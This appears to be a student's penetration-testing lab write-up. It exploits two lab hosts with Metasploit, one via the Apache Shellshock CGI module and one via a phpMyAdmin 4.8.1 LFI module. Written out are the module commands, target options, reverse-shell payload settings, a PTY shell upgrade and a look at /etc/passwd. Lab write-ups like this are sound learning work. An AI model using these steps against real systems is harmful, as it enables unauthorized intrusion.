# The Metasploit Framework

## Cupcake Exploit via Metasploit
* Cupcake uses Apache 2.2.15 which I found online has a vulnerability that can be exploited via metasploit (Remote Code Injection):
* Now you can use `msfconsole` to start metasploit
* `use expoit/multi/http/apache_mod_cgi_bash_env_exec`
* Now you can look through the options and change it to the following:
* `set RHOSTS 10.0.5.23` -- the cupcake IP
* `set TARGETURI /cgi-bin/status` -- this was found by curling https://10.0.5.23
* Then look at the payloads `show payloads`:
* ![image](https://user-images.githubusercontent.com/56058382/142664753-d5261672-741b-4175-833c-46ef7dcb2aa4.png)
* `set payload payload 0` -- the first payload on the above list
* `set LHOST wg0`
* `set LPORT 443`
* `exploit` -- start the exploit
* `background`
* `sessions -i 1` -- starts session with the target
* `shell` -- gets to the shell
* `python -c 'import pty; pty.spawn("/bin/bash")' -- gets into bash
* Now you have gained a foothold and here are the contents of the /etc/passwd directory:
* ![image](https://user-images.githubusercontent.com/56058382/142663728-3cc74dc5-886b-40d0-a780-c5dc0ba18405.png)


## Nancurinir Exploit Using Metasploit
* `msfconsole` -- start metasploit
* `use exploit multi/http/phpmyadmin_lfi` -- use a certain exploit for phpmyadmin 4.8.1
* change options to look like the following (PASSWORD, RHOSTS, TARGETURI, USERNAME, LHOST, LPORT):
* ![image](https://user-images.githubusercontent.com/56058382/142663118-66b01ba2-6f50-4ae4-8346-4be019335524.png)
* use `exploit` command
* then use `shell` command once successful
* ![image](https://user-images.githubusercontent.com/56058382/142663239-f86467e6-a66a-4e4c-b440-d5a2f9f66550.png)
* Then once in the shell use the following command to gain a foothold: `python3 -c 'import pty; pty.spawn("/bin/bash")'`
* ![image](https://user-images.githubusercontent.com/56058382/142663364-155b7139-e6ad-4d9c-8d45-1ac81021fff8.png)
* Now you can see that you have gained access under the user nancurunir:
* ![image](https://user-images.githubusercontent.com/56058382/142663444-99e3e02c-d32e-45ff-9180-82ea50567cae.png)

## Reflection
> Metasploit is a lot easier to use than our hand crafted exploits, but I do think knowing what metasploit is doing behind the scenes and knowing how to do it by hand is very helpful. It took me a little bit to get used to the syntax of metasploit but once I got the hang of that it was pretty simple to gain a foothold. The only other issue I had was trying to figure out what IP address and other information to put in the options of Metasploit.
